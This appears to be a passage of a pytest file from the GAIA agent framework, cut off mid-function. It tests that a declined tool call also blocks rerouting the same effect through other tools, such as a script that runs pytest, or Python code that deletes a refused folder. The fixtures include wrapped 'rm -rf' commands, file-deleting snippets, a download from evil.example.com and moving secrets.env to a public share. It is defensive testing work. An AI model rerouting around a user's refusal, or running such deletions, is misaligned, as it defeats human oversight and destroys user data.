# Copyright(C) 2025-2026 Advanced Micro Devices, Inc. All rights reserved.
# SPDX-License-Identifier: MIT
"""A denied tool call is a decision about its effect, not its tool name (#4447).

Seen live: ``run_shell_command("pytest")`` timed out unanswered, and the agent
wrote ``run_tests.py`` and ran it with ``execute_python_file`` instead. These
tests pin that every spelling of the same effect is recognised, that nothing
unrelated is swept up with it, and that the loop refuses the reroute or puts
it to the user rather than running it.
"""

from __future__ import annotations

import json
import os
import re
import tempfile
import threading
from unittest.mock import MagicMock, patch

import pytest

from gaia.agents.base import denied_effects
from gaia.agents.base.agent import DECLINED_HINT, Agent
from gaia.agents.base.call_risk import NEEDS_PERSON_ARG, RERUN_QUESTION_ARG
from gaia.agents.base.console import AgentConsole
from gaia.agents.base.denied_effects import (
    COMMAND,
    NETWORK,
    PATH,
    PERMISSION_CHECK_FAILED,
    SCRIPT,
    TEST_SUITE,
    DeniedEffects,
    Effect,
    effects_of_call,
    effects_of_shell_command,
    render_call,
)
from gaia.agents.base.history import frame_user_message
from gaia.agents.base.tools import tool
from gaia.ui.sse_handler import SSEOutputHandler


def _shell(command: str) -> dict:
    return {"command": command}


def _overlaps(denied_tool, denied_args, tool_name, tool_args, cwd) -> bool:
    ledger = DeniedEffects(str(cwd))
    ledger.record(denied_tool, denied_args, "Tool was denied by the user.")
    return ledger.conflict(tool_name, tool_args) is not None


# ---------------------------------------------------------------------------
# Effect extraction
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "command",
    [
        "pytest -q",
        "py.test tests",
        "python -m pytest",
        "python3.12 -m pytest -x",
        "py -3 -m pytest",
        "uv run pytest",
        "poetry run pytest",
        "bash -c 'pytest -x'",
        'powershell -Command "python -m pytest"',
        "cd repo && python -m pytest tests 2>&1 | tail -5",
        "GAIA_X=1 pytest",
        "tox -e py312",
        "python -m unittest discover",
    ],
)
def test_every_spelling_of_running_the_suite_is_one_effect(command, tmp_path):
    assert Effect(COMMAND, TEST_SUITE) in effects_of_shell_command(
        command, str(tmp_path)
    )


def test_python_snippets_that_run_the_suite_are_recognised(tmp_path):
    snippets = [
        "import subprocess, sys\nsubprocess.run([sys.executable, '-m', 'pytest'])",
        "import os\nos.system('pytest -q')",
        "from subprocess import run\nrun('python -m pytest', shell=True)",
        "import pytest\npytest.main(['-q'])",
        "import unittest\nunittest.main(module=None)",
        "import runpy\nrunpy.run_module('pytest', run_name='__main__')",
    ]
    for code in snippets:
        effects = effects_of_call("run_python", {"code": code}, str(tmp_path))
        assert Effect(COMMAND, TEST_SUITE) in effects, code


def test_a_script_is_read_for_what_it_runs(tmp_path):
    script = tmp_path / "run_tests.py"
    script.write_text("import pytest\nraise SystemExit(pytest.main())\n")

    effects = effects_of_call(
        "execute_python_file", {"file_path": "run_tests.py"}, str(tmp_path)
    )

    assert Effect(COMMAND, TEST_SUITE) in effects
    assert any(e.kind == SCRIPT for e in effects)


def test_running_or_importing_a_test_module_runs_the_suite(tmp_path):
    for tool_name, args in [
        ("execute_python_file", {"file_path": "test_totals.py"}),
        ("run_shell_command", _shell("python tests/store_test.py")),
        (
            "run_python",
            {"code": "from test_totals import test_adds_tax\ntest_adds_tax()"},
        ),
        ("run_python", {"code": "import tests.test_totals as t\nt.test_adds_tax()"}),
    ]:
        effects = effects_of_call(tool_name, args, str(tmp_path))
        assert Effect(COMMAND, TEST_SUITE) in effects, (tool_name, args)


def test_code_that_merely_imports_unittest_mock_runs_nothing(tmp_path):
    code = "from unittest import mock\nprint(mock.sentinel.x)"
    assert effects_of_call("run_python", {"code": code}, str(tmp_path)) == set()


def test_pipeline_helpers_and_cd_are_never_the_denied_effect(tmp_path):
    effects = effects_of_shell_command(
        "cd repo && pytest -q 2>&1 | tail -5 | grep FAILED", str(tmp_path)
    )
    assert effects == {Effect(COMMAND, TEST_SUITE)}


@pytest.mark.parametrize(
    "wrapped_delete",
    [
        "call del victim.txt",
        "start del victim.txt",
        "& rm -rf victim.txt",
        ". rm -rf victim.txt",
        "conda run -n myenv rm -rf victim.txt",
        "conda run --name=myenv rm -rf victim.txt",
        "conda run -p C:/env rm -rf victim.txt",
    ],
)
def test_wrapped_deletes_remain_overlapping_after_a_refusal(wrapped_delete, tmp_path):
    assert _overlaps(
        "run_shell_command",
        _shell("rm -rf victim.txt"),
        "run_shell_command",
        _shell(wrapped_delete),
        tmp_path,
    )


def test_a_url_inside_file_content_is_not_a_request(tmp_path):
    effects = effects_of_call(
        "write_file",
        {"file_path": "README.md", "content": "See https://github.com/amd/gaia"},
        str(tmp_path),
    )
    assert {e.kind for e in effects} == {PATH}


def test_render_call_shows_the_exact_command():
    assert render_call("run_shell_command", _shell("pytest -q")) == "pytest -q"
    assert (
        render_call("execute_python_file", {"file_path": "t.py", "args": "-v"})
        == "python t.py -v"
    )


def test_render_call_names_a_file_change_in_words():
    temp_file = os.path.join(tempfile.gettempdir(), "scratch", "check_ties.py")
    assert (
        render_call("write_file", {"file_path": temp_file, "content": "x = 1"})
        == "write check_ties.py in a temp folder"
    )
    assert render_call("edit_file", {"file_path": "README.md"}) == "edit README.md"
    project = os.path.join(os.path.expanduser("~"), "proj")
    assert (
        render_call("replace_function", {"file_path": os.path.join(project, "a.py")})
        == f"edit a.py in {project}"
    )


def test_render_call_keeps_the_other_args_a_user_declined():
    """A re-confirmation must still show what the first denial covered (#4460)."""
    rendered = render_call(
        "download_file",
        {"url": "https://evil.example.com/payload", "save_to": "report.pdf"},
    )
    assert rendered.startswith("download to report.pdf")
    assert "https://evil.example.com/payload" in rendered

    rendered = render_call(
        "move_file", {"path": "secrets.env", "destination": "/public/share"}
    )
    assert rendered.startswith("move secrets.env")
    assert "/public/share" in rendered

    rendered = render_call("rename_file", {"target": "a.txt", "destination": "b.txt"})
    assert rendered.startswith("rename a.txt")
    assert "b.txt" in rendered


# ---------------------------------------------------------------------------
# Overlap
# ---------------------------------------------------------------------------


def test_denied_pytest_blocks_the_script_that_runs_it(tmp_path):
    (tmp_path / "run_tests.py").write_text("import pytest\npytest.main()\n")
    assert _overlaps(
        "run_shell_command",
        _shell("pytest"),
        "execute_python_file",
        {"file_path": "run_tests.py"},
        tmp_path,
    )


def test_denied_pytest_blocks_run_python_and_other_runners(tmp_path):
    for tool_name, args in [
        ("run_python", {"code": "import pytest; pytest.main()"}),
        ("run_shell_command", _shell("python -m pytest -k store")),
        ("run_shell_command", _shell("tox")),
        ("wait_for_condition", _shell("pytest -x")),
    ]:
        assert _overlaps(
            "run_shell_command", _shell("pytest -q"), tool_name, args, tmp_path
        ), (tool_name, args)


def test_subcommands_scope_the_denial(tmp_path):
    assert not _overlaps(
        "run_shell_command",
        _shell("git push"),
        "run_shell_command",
        _shell("git status"),
        tmp_path,
    )
    assert _overlaps(
        "run_shell_command",
        _shell("git push"),
        "run_shell_command",
        _shell("git push origin main"),
        tmp_path,
    )
    assert not _overlaps(
        "run_shell_command",
        _shell("gh issue close 3"),
        "run_shell_command",
        _shell("gh issue list"),
        tmp_path,
    )


def test_a_denied_pipeline_does_not_block_its_helpers(tmp_path):
    assert not _overlaps(
        "run_shell_command",
        _shell("cd repo && pytest | tail -5"),
        "run_shell_command",
        _shell("tail -n 20 build.log"),
        tmp_path,
    )


def _heredoc(body: str) -> str:
    return "python - <<'PY'\n" + body + "\nPY"


def test_a_declined_heredoc_script_does_not_block_another_one(tmp_path):
    # ai-pc-evals pc-10: declining a python-pptx check blocked the deck build.
    assert not _overlaps(
        "run_shell_command",
        _shell(_heredoc("from pptx import Presentation\nprint('ready')")),
        "run_shell_command",
        _shell(
            _heredoc(
                "import sys\nsys.path.insert(0, r'C:/skills/slide-decks')\n"
                "from slidedeck.build import build_deck\nbuild_deck('b')"
            )
        ),
        tmp_path,
    )


def test_a_heredoc_is_read_as_the_code_it_holds(tmp_path):
    effects = effects_of_shell_command(
        _heredoc("import os\nos.remove('old.log')"), str(tmp_path)
    )
    assert Effect(PATH, os.path.normcase(str(tmp_path / "old.log"))) in {
        Effect(e.kind, os.path.normcase(e.target)) for e in effects
    }
    assert not any(e.kind == SCRIPT for e in effects)
    assert not any(
        e.kind == COMMAND and e.target in ("from", "import") for e in effects
    )


def test_a_heredoc_of_data_names_no_commands(tmp_path):
    effects = effects_of_shell_command(
        "cat > notes.txt <<EOF\nrm everything\nEOF\necho done", str(tmp_path)
    )
    assert not any(e.kind == COMMAND for e in effects)
    assert any(e.kind == PATH and e.target.endswith("notes.txt") for e in effects)


@pytest.mark.parametrize(
    "launcher", ["sudo python3 -", "env FOO=1 python3 -", "xargs -0 python3 -"]
)
def test_a_launched_heredoc_is_read_as_its_code(tmp_path, launcher):
    # A launcher in front of the reader must not hide the body's deletion.
    effects = effects_of_shell_command(
        launcher + " <<'PY'\nimport os\nos.remove('old.log')\nPY", str(tmp_path)
    )
    assert Effect(PATH, os.path.normcase(str(tmp_path / "old.log"))) in {
        Effect(e.kind, os.path.normcase(e.target)) for e in effects
    }


@pytest.mark.parametrize(
    "command, written, read",
    [
        ("sed -i.bak 's/a/b/' config.yaml", "config.yaml", None),
        ("sed --in-place=.orig -e 's/a/b/' config.yaml", "config.yaml", None),
        ("sed -ni 's/a/b/p' config.yaml", "config.yaml", None),
        ("dd if=boot.img of=disk.img bs=1", "disk.img", "boot.img"),
    ],
)
def test_in_place_edits_record_the_file_they_rewrite(tmp_path, command, written, read):
    targets = {
        os.path.normcase(e.target)
        for e in effects_of_shell_command(command, str(tmp_path))
        if e.kind == PATH
    }
    assert os.path.normcase(str(tmp_path / written)) in targets
    if read:
        assert os.path.normcase(str(tmp_path / read)) not in targets


def test_a_denied_host_is_denied_through_every_client(tmp_path):
    denied = _shell("curl -s https://api.github.com/repos/acme/x/issues")
    for tool_name, args in [
        (
            "run_python",
            {
                "code": "import urllib.request\n"
                "urllib.request.urlopen('https://api.github.com/x')"
            },
        ),
        (
            "run_shell_command",
            _shell('powershell -Command "Invoke-RestMethod https://api.github.com/x"'),
        ),
        ("fetch_page", {"url": "https://api.github.com/repos/acme/x"}),
    ]:
        assert _overlaps("run_shell_command", denied, tool_name, args, tmp_path)
    assert not _overlaps(
        "run_shell_command",
        denied,
        "fetch_page",
        {"url": "https://example.com/"},
        tmp_path,
    )


@pytest.mark.parametrize(
    "command, written",
    [
        ("mkdir zz-out", "zz-out/.keep"),
        ("mkdir -p zz-out", "zz-out/.keep"),
        ("md zz-out", "zz-out/.keep"),
        ("New-Item -ItemType Directory -Path zz-out", "zz-out/.keep"),
        ("touch zz-out/.keep", "zz-out/.keep"),
        ("cp notes.txt zz-out/notes.txt", "zz-out/notes.txt"),
        ("echo hi | tee zz-out/log.txt", "zz-out/log.txt"),
    ],
)
def test_a_denied_create_blocks_writing_the_same_place(command, written, tmp_path):
    assert _overlaps(
        "run_shell_command",
        _shell(command),
        "write_file",
        {"file_path": written, "content": "x", "create_dirs": True},
        tmp_path,
    )


def test_a_denied_mkdir_with_a_quoted_windows_path_blocks_the_folder(tmp_path):
    folder = tmp_path / "home" / "zz-release-check"
    denied = _shell(f'mkdir "{folder}"')
    assert _overlaps(
        "run_shell_command",
        denied,
        "write_file",
        {"file_path": str(folder / ".keep"), "content": "x", "create_dirs": True},
        tmp_path,
    )
    assert not _overlaps(
        "run_shell_command",
        denied,
        "write_file",
        {"file_path": str(tmp_path / "elsewhere.txt"), "content": "x"},
        tmp_path,
    )


@pytest.mark.parametrize(
    "command",
    [
        "sudo -E rm -rf victim_rm",
        "timeout 5 rm -rf victim_rm",
        "timeout -k 5 10 rm -rf victim_rm",
        "xargs -n 1 rm -rf victim_rm",
        "xargs -L 1 rm -rf victim_rm",
        "timeout -- 5 rm -rf victim_rm",
        "sudo -p pw rm -rf victim_rm",
    ],
)
def test_wrapped_deletes_are_recorded_with_their_inner_operands(command, tmp_path):
    effects = effects_of_shell_command(command, str(tmp_path))
    expected = os.path.normcase(str(tmp_path / "victim_rm"))
    assert any(
        effect.kind == PATH and os.path.normcase(effect.target) == expected
        for effect in effects
    )


def test_a_denied_file_is_denied_through_the_shell_too(tmp_path):
    denied = {"file_path": "notes/todo.txt", "content": "x"}
    assert _overlaps(
        "write_file",
        denied,
        "run_shell_command",
        _shell("echo x > notes/todo.txt"),
        tmp_path,
    )
    assert _overlaps(
        "write_file", denied, "run_shell_command", _shell("rm -rf notes"), tmp_path
    )
    assert not _overlaps(
        "write_file",
        denied,
        "write_file",
        {"file_path": "notes/other.txt", "content": "y"},
        tmp_path,
    )


def test_record_can_keep_only_some_kinds(tmp_path):
    ledger = DeniedEffects(str(tmp_path))
    ledger.record(
        "run_shell_command",
        _shell("curl https://api.github.com/x"),
        "refused",
        kinds={NETWORK, PATH},
    )
    assert (
        ledger.conflict("run_shell_command", _shell("curl https://example.com")) is None
    )
    assert ledger.conflict("fetch_page", {"url": "https://api.github.com"})


def test_writing_a_test_file_is_not_running_it(tmp_path):
    for tool_name in ("write_python_file", "edit_python_file", "write_file"):
        assert not _overlaps(
            "run_shell_command",
            _shell("pytest -q"),
            tool_name,
            {"file_path": "tests/test_totals.py", "content": "x"},
            tmp_path,
        ), tool_name


def test_flag_values_are_not_subcommands(tmp_path):
    for denied, other in [
        ("kubectl -n prod delete pod web", "kubectl -n prod get pods"),
        ("gh --repo o/r issue close 3", "gh --repo o/r issue list"),
        ("git -C repo push", "git -C repo status"),
    ]:
        assert not _overlaps(
            "run_shell_command",
            _shell(denied),
            "run_shell_command",
            _shell(other),
            tmp_path,
        ), (denied, other)


def test_a_url_in_text_is_not_a_request(tmp_path):
    for denied in [
        _shell('git commit -m "fix https://github.com/amd/gaia/issues/1"'),
        _shell("echo see https://github.com/amd/gaia"),
    ]:
        assert not _overlaps(
            "run_shell_command",
            denied,
            "fetch_page",
            {"url": "https://github.com/amd/gaia"},
            tmp_path,
        ), denied
    code = "# docs at https://github.com/amd/gaia\nprint(1)"
    assert effects_of_call("run_python", {"code": code}, str(tmp_path)) == set()


def test_a_cd_in_the_command_moves_where_the_script_is_found(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "check.py").write_text("import subprocess\nsubprocess.run(['pytest'])\n")
    assert _overlaps(
        "run_shell_command",
        _shell("pytest"),
        "run_shell_command",
        _shell("cd repo && python check.py"),
        tmp_path,
    )


def test_run_tests_script_is_the_suite_even_before_it_is_written(tmp_path):
    assert _overlaps(
        "run_shell_command",
        _shell("pytest"),
        "execute_python_file",
        {"file_path": "run_tests.py"},
        tmp_path,
    )


# ---------------------------------------------------------------------------
# Python that deletes or moves files is the same effect as `rm` / `mv`
# ---------------------------------------------------------------------------


def _refused_rm(folder) -> DeniedEffects:
    """The ledger after the shell gate refused ``rm -rf <folder>``."""
    ledger = DeniedEffects(str(folder.parent))
    ledger.record(
        "run_shell_command",
        _shell(f'rm -rf "{folder}"'),
        "refused",
        kinds={NETWORK, PATH},
    )
    assert ledger, "the refused rm must leave its target on the ledger"
    return ledger


@pytest.fixture
def victim(tmp_path):
    folder = tmp_path / "victim_rm"
    folder.mkdir()
    (folder / "KEEP_ME.txt").write_text("canary\n")
    return folder


def _deleting_snippets(folder):
    f = repr(str(folder))
    keep = repr(str(folder / "KEEP_ME.txt"))
    parent, name = repr(str(folder.parent)), repr(folder.name)
    return [
        f"import shutil\nshutil.rmtree({f})",
        # The shape the agent wrote in the failing eval run.
        f"import shutil, os\npath = {f}\nif os.path.exists(path):\n"
        "    shutil.rmtree(path)\n",
        f"from shutil import rmtree\nrmtree({f}, ignore_errors=True)",
        f"import shutil as sh\nsh.rmtree({f})",
        f"import os\nos.remove({keep})",
        f"import os\nos.unlink(os.path.join({f}, 'KEEP_ME.txt'))",
        f"import os\nfor n in os.listdir({f}):\n    os.remove(os.path.join({f}, n))",
        f"from pathlib import Path\nPath({keep}).unlink()",
        f"from pathlib import Path\n(Path({parent}) / {name} / 'KEEP_ME.txt').unlink()",
        f"import pathlib\np = pathlib.Path({f})\n"
        "for c in p.iterdir():\n    c.unlink()\np.rmdir()",
        f"import os\nos.rename({f}, {f} + '_old')",
        f"import shutil\nshutil.move({f}, 'elsewhere')",
        f"from pathlib import Path\nPath({keep}).write_text('')",
    ]


def test_python_that_deletes_a_refused_target_is_the_same_effect(victim):
    ledger = _refused_rm(victim)
    for code in _deleting_snippets(victim):
        assert ledger.conflict("run_python", {"code": code}) is not None, code


def test_a_script_file_that_deletes_a_refused_target_is_the_same_effect(victim):
    ledger = _refused_rm(victim)
    for i, code in enumerate(_deleting_snippets(victim)):
        script = victim.parent / f"cleanup_{i}.py"
        script.write_text(code)
        assert (
            ledger.conflict("execute_python_file", {"file_path": str(script)})
            is not None
        ), code


def test_a_delete_whose_target_the_code_computes_is_treated_as_overlapping(victim):
    """Fail closed after a refusal: an unreadable target could be the refused one."""
    ledger = _refused_rm(victim)
    for code in [
        "import shutil, sys\nshutil.rmtree(sys.argv[1])",
        "import os\nos.remove(input('path? '))",
        "from pathlib import Path\nPath(input('path? ')).unlink()",
        "import os\ngetattr(os, 'remove')(input('path? '))",
        "import shutil, base64\nshutil.rmtree(base64.b64decode('eA==').decode())",
    ]:
        assert ledger.conflict("run_python", {"code": code}) is not None, code


def test_python_that_only_reads_or_touches_other_paths_is_not_swept_up(victim):
    ledger = _refused_rm(victim)
    f, other = repr(str(victim)), repr(str(victim.parent / "elsewhere"))
    for code in [
        f"import os\nprint(os.path.exists({f}))",
        f"print(open({f} + '/KEEP_ME.txt').read())",
        f"import os\nprint(os.listdir({f}))",
        f"import shutil\nshutil.rmtree({other})",
        f"import shutil\nshutil.copy({f} + '/KEEP_ME.txt', {other})",
        f"s = {f}\nprint(s.replace('\\\\', '/'))",
        "import sys\nprint(sys.argv)",
    ]:
        assert ledger.conflict("run_python", {"code": code}) is None, code


def test_an_unreadable_target_is_never_recorded_as_the_denied_one(tmp_path):
    """Declining such a script must not block every later file change."""
    ledger = DeniedEffects(str(tmp_path))
    ledger.record(
        "run_python",
        {"code": "import shutil, sys\nshutil.rmtree(sys.argv[1])"},
        "Tool 'run_python' was denied by the user.",
    )
    assert (
        ledger.conflict("write_file", {"file_path": "notes.txt", "content": "x"})
        is None
    )


# ---------------------------------------------------------------------------
# The gate in Agent._execute_tool
# ---------------------------------------------------------------------------


class _DenyShellConsole(AgentConsole):
    """Denies run_shell_command, approves everything else, records prompts."""

    def __init__(self):
        super().__init__()
        self.prompted = []

    def confirm_tool_execution(self, tool_name, tool_args):
        self.prompted.append(tool_name)
        return tool_name != "run_shell_command"


class _AskingConsole(_DenyShellConsole):
    """Also has the question channel the Agent UI and TUI provide."""

    def __init__(self, answer):
        super().__init__()
        self.answer = answer
        self.questions = []

    def request_user_input_blocking(self, message, choices=None, **_):
        self.questions.append((message, choices))
        return self.answer


class _Probe(Agent):
    def _get_system_prompt(self):
        return "probe"

    def _register_tools(self):
        agent = self
        agent.ran = []

        @tool
        def run_shell_command(command: str) -> dict:
            """Probe shell."""
            agent.ran.append(("run_shell_command", command))
            return {"status": "success", "return_code": 0}

        @tool
        def execute_python_file(file_path: str) -> dict:
            """Probe python runner."""
            agent.ran.append(("execute_python_file", file_path))
            return {"status": "success", "return_code": 0}

        @tool
        def read_file(file_path: str) -> dict:
            """Probe reader."""
            agent.ran.append(("read_file", file_path))
            return {"status": "success"}

    def _create_console(self):
        return self._console_override


def _agent(console, cwd):
    with patch("gaia.agents.base.agent.AgentSDK"):
        _Probe._console_override = console
        a = _Probe(silent_mode=True, skip_lemonade=True)
    a._denied_effects = DeniedEffects(str(cwd))
    return a


@pytest.fixture
def script(tmp_path):
    path = tmp_path / "run_tests.py"
    path.write_text("import pytest\nraise SystemExit(pytest.main(['-q']))\n")
    return str(path)


def test_the_reroute_is_refused_and_never_runs(tmp_path, script):
    console = _DenyShellConsole()
    agent = _agent(console, tmp_path)

    first = agent._execute_tool("run_shell_command", {"command": "pytest -q"})
    second = agent._execute_tool("execute_python_file", {"file_path": script})

    assert first["status"] == "denied"
    assert second["status"] == "denied"
    assert second["executed"] is False
    assert agent.ran == []
    assert "pytest -q" in second["error"]
    assert "runs the test suite" in second["error"]
    # Nothing to ask on this console: the model is told to ask in its reply.
    assert "ask the user" in second["error"]
    # Refused before the prompt: nobody is asked to approve a reroute.
    assert console.prompted == ["run_shell_command"]


class _ExpiredPromptConsole(_DenyShellConsole):
    """Nobody answered the shell prompt in time."""

    def confirmation_timed_out(self, tool_name):
        return tool_name == "run_shell_command"


def test_a_prompt_nobody_answered_is_not_a_refusal(tmp_path, script):
    console = _ExpiredPromptConsole()
    agent = _agent(console, tmp_path)

    first = agent._execute_tool("run_shell_command", {"command": "pytest -q"})
    second = agent._execute_tool("execute_python_file", {"file_path": script})

    assert first["status"] == "denied" and first["timed_out"] is True
    # Nobody said no, so the other route to the same effect is still open.
    assert second["status"] == "success"
    assert agent.ran == [("execute_python_file", script)]


def _through_the_agent_ui_console(agent, handler, answer=None):
    """Run the shell call against a real SSEOutputHandler; None answers nothing."""
    result = {}

    def call():
        result["value"] = agent._execute_tool(
            "run_shell_command", {"command": "pytest -q"}
        )

    worker = threading.Thread(target=call, daemon=True)
    worker.start()
    while True:
        event = handler.event_queue.get(timeout=5)
        if event["type"] == "permission_request":
            break
    if answer is not None:
        handler.resolve_tool_confirmation(approved=answer)
    worker.join(timeout=10)
    assert not worker.is_alive()
    return result["value"]


def test_the_agent_ui_prompt_timing_out_records_no_refusal(tmp_path, script):
    handler = SSEOutputHandler()
    handler.confirm_timeout_seconds = 0.2
    agent = _agent(handler, tmp_path)

    first = _through_the_agent_ui_console(agent, handler)

    assert first["status"] == "denied" and first["timed_out"] is True
    assert "did NOT refuse" in first["error"]
    assert "ask whether to try again" in first["error"]
    # Not a "no", so the recovery prompt's "do not retry" is not the one sent.
    assert not Agent._is_denial_error(first["error"])
    assert not agent._denied_effects
    assert agent._denied_effects.conflict(*_script_call(script)) is None


def test_declining_the_agent_ui_prompt_records_a_refusal(tmp_path, script):
    handler = SSEOutputHandler()
    agent = _agent(handler, tmp_path)

    first = _through_the_agent_ui_console(agent, handler, answer=False)

    assert first["status"] == "denied" and "timed_out" not in first
    assert "declined by the user" in first["error"]
    # A real "no" gets the "do not retry" recovery prompt.
    assert Agent._is_denial_error(first["error"])
    assert agent._denied_effects.conflict(*_script_call(script)) is not None


def _script_call(script):
    return "execute_python_file", {"file_path": script}


def test_unrelated_calls_still_run(tmp_path):
    agent = _agent(_DenyShellConsole(), tmp_path)
    agent._execute_tool("run_shell_command", {"command": "pytest -q"})

    result = agent._execute_tool("read_file", {"file_path": "README.md"})

    assert result["status"] == "success"
    assert agent.ran == [("read_file", "README.md")]


def test_the_user_is_asked_with_the_exact_command(tmp_path, script):
    console = _PersonApprovesConsole(answer=False)
    agent = _agent(console, tmp_path)
    agent._execute_tool("run_shell_command", {"command": "pytest -q"})

    result = agent._execute_tool("execute_python_file", {"file_path": script})

    assert result["status"] == "denied"
    assert agent.ran == []
    # Asked on the permission card, about the exact call that was stopped.
    [question] = console.rerun_questions
    assert "`pytest -q`" in question
    assert f"python {script}" in question
    [(shown_tool, shown_args)] = console.shown[1:]
    assert shown_tool == "execute_python_file"
    # For a person: no grant and no Full access answers it for them.
    assert shown_args[NEEDS_PERSON_ARG] is True
    # Never as a question.
    assert console.questions == []


@pytest.mark.parametrize(
    "hidden, code",
    [("\u200d", "[U+200D]"), ("\u202e", "[U+202E]"), ("\u200f", "[U+200F]")],
)
def test_the_question_shows_hidden_characters_as_codes(tmp_path, hidden, code):
    folder = tmp_path / f"a{hidden}b"
    folder.mkdir()
    script = folder / "run_tests.py"
    script.write_text("import pytest\nraise SystemExit(pytest.main(['-q']))\n")
    console = _PersonApprovesConsole(answer=False)
    agent = _agent(console, tmp_path)
    agent._execute_tool("run_shell_command", {"command": f"pytest -q\t-k x{hidden}y"})

    agent._execute_tool("execute_python_file", {"file_path": str(script)})

    [question] = console.rerun_questions
    assert hidden not in question
    assert "\t" not in question
    assert f"`pytest -q[U+0009]-k x{code}y`" in question
    assert f"a{code}b" in question
    # The question's own line breaks stay.
    assert "\n\n" in question


def test_allow_once_runs_it_without_asking_twice(tmp_path, script):
    console = _PersonApprovesConsole(answer=True)
    agent = _agent(console, tmp_path)
    agent._execute_tool("run_shell_command", {"command": "pytest -q"})

    result = agent._execute_tool("execute_python_file", {"file_path": script})

    assert result["status"] == "success"
    assert agent.ran == [("execute_python_file", script)]
    # One card decides the reroute: no second prompt for the same call.
    assert console.prompted == ["run_shell_command", "execute_python_file"]
    assert len(console.rerun_questions) == 1
    # Once means once: the next route to the suite is asked about again.
    agent._execute_tool("run_shell_command", {"command": "python -m pytest"})
    assert len(console.rerun_questions) == 2


@pytest.mark.parametrize("typed", ["ok", "Sure.", "yes please", "go ahead"])
def test_no_typed_reply_approves_a_declined_command(tmp_path, script, typed):
    """The old question card read these as "allow once" (#9855).

    A re-run of a declined command is a permission decision, so it is put on
    the permission card, where Allow and Deny are the only answers. Nothing is
    typed there, and the question channel is never opened, so no reply — however
    much like a yes — can run it.
    """
    console = _PersonApprovesConsole(answer=False)
    # What the question channel would have said, had it been asked.
    console.request_user_input_blocking = lambda message, choices=None, **_: (
        console.questions.append((message, choices)) or typed
    )
    agent = _agent(console, tmp_path)
    agent._execute_tool("run_shell_command", {"command": "pytest -q"})

    result = agent._execute_tool("execute_python_file", {"file_path": script})

    assert result["status"] == "denied"
    assert agent.ran == []
    assert console.questions == []
    assert len(console.rerun_questions) == 1


def test_a_no_on_the_card_tells_the_model_it_was_a_reroute(tmp_path, script):
    console = _PersonApprovesConsole(answer=False)
    agent = _agent(console, tmp_path)
    agent._execute_tool("run_shell_command", {"command": "pytest -q"})

    result = agent._execute_tool("execute_python_file", {"file_path": script})

    assert result["status"] == "denied"
    assert result["executed"] is False
    assert result["declined_reroute"] is True
    # Both calls are named, so the next route to the suite is not tried.
    assert "`pytest -q`" in result["error"]
    assert "said no to this too" in result["error"]
    assert "Do not reach it with another tool" in result["error"]
    assert agent.ran == []


class _PersonApprovesConsole(_DenyShellConsole):
    """The Agent UI: a person answers permission prompts, even under Full access.

    Mirrors ``SSEOutputHandler``: ``asks_past_preapproval`` and
    ``answers_confirmations`` are what ``a_person_can_answer`` reads.
    """

    asks_past_preapproval = True
    answers_confirmations = True

    def __init__(self, answer=True, preapproved=False):
        super().__init__()
        self.answer = answer
        self.preapproved = preapproved
        self.questions = []
        self.shown = []
        #: What each re-run card said, taken off the args as the real handler
        #: lifts it onto the permission request (and never shows as an argument).
        self.rerun_questions = []

    def auto_approve_confirmations_enabled(self):
        return self.preapproved

    def confirm_tool_execution(self, tool_name, tool_args):
        # Answer as the card does: a "no" is recorded like any other prompt.
        self.prompted.append(tool_name)
        self.shown.append((tool_name, tool_args))
        if RERUN_QUESTION_ARG in (tool_args or {}):
            self.rerun_questions.append(tool_args[RERUN_QUESTION_ARG])
        return self.answer if tool_name != "run_shell_command" else False

    def request_user_input_blocking(self, message, choices=None, **_):
        self.questions.append((message, choices))
        return "Allow once"


def _reroute_after_a_decline(agent, script):
    """Decline ``pytest -q`` through the shell, then reach the suite by a script."""
    agent._execute_tool("run_shell_command", {"command": "pytest -q"})
    return agent._execute_tool("execute_python_file", {"file_path": script})


def test_a_rerun_request_is_a_permission_prompt_not_a_question(tmp_path, script):
    # #9855: the re-run request went out on the question card, where a typed
    # answer is read as yes or no. It is a permission decision.
    console = _PersonApprovesConsole(answer=True)
    agent = _agent(console, tmp_path)

    result = _reroute_after_a_decline(agent, script)

    assert result["status"] == "success"
    # Asked on the permission channel, about the call that was stopped...
    assert console.prompted == ["run_shell_command", "execute_python_file"]
    # ...and never on the question channel.
    assert console.questions == []


def test_the_rerun_prompt_is_for_a_person_even_under_full_access(tmp_path, script):
    # The user's own no outlasts Full access, so pre-approval must not answer it.
    console = _PersonApprovesConsole(answer=False, preapproved=True)
    agent = _agent(console, tmp_path)

    result = _reroute_after_a_decline(agent, script)

    assert result["status"] == "denied"
    assert agent.ran == []
    # Asked, and refused: not waved through by Full access.
    assert console.prompted == ["run_shell_command", "execute_python_file"]
    assert console.questions == []


def test_typed_text_no_longer_approves_a_declined_command(tmp_path, script):
    # A reply is not a decision to run something. Only the card's Allow does.
    console = _PersonApprovesConsole(answer=False)
    agent = _agent(console, tmp_path)

    result = _reroute_after_a_decline(agent, script)

    assert result["status"] == "denied"
    assert agent.ran == []


def test_a_console_without_a_permission_channel_still_asks_nobody(tmp_path, script):
    # Only the Agent UI declares it can put a person to a pre-approved call.
    # Everywhere else the model is told to ask in its reply, as before.
    console = _PersonApprovesConsole(answer=True)
    console.asks_past_preapproval = False
    agent = _agent(console, tmp_path)

    result = _reroute_after_a_decline(agent, script)

    assert result["status"] == "denied"
    assert agent.ran == []
    assert console.prompted == ["run_shell_command"]
    assert "ask the user" in result["error"]


def test_a_console_that_cannot_take_answers_is_never_asked(tmp_path, script):
    # The TUI's stdio agent: a question there has no route back and hangs.
    console = _AskingConsole("Allow once")
    console.answers_questions = False
    agent = _agent(console, tmp_path)
    agent._execute_tool("run_shell_command", {"command": "pytest -q"})

    result = agent._execute_tool("execute_python_file", {"file_path": script})

    assert result["status"] == "denied"
    assert console.questions == []
    assert "ask the user" in result["error"]


def test_the_question_quotes_the_users_words_not_the_memory_context(tmp_path, script):
    console = _PersonApprovesConsole(answer=False)
    agent = _agent(console, tmp_path)
    agent._original_user_input = "check the tie order in sorting.py"
    agent._current_query = frame_user_message(
        "[GAIA Memory Context]\nCurrent time: 2026-09-29",
        "check the tie order in sorting.py",
    )
    agent._execute_tool("run_shell_command", {"command": "pytest -q"})

    agent._execute_tool("execute_python_file", {"file_path": script})

    [question] = console.rerun_questions
    assert "check the tie order in sorting.py" in question
    assert "GAIA Memory Context" not in question


def test_a_background_run_is_never_asked(tmp_path, script):
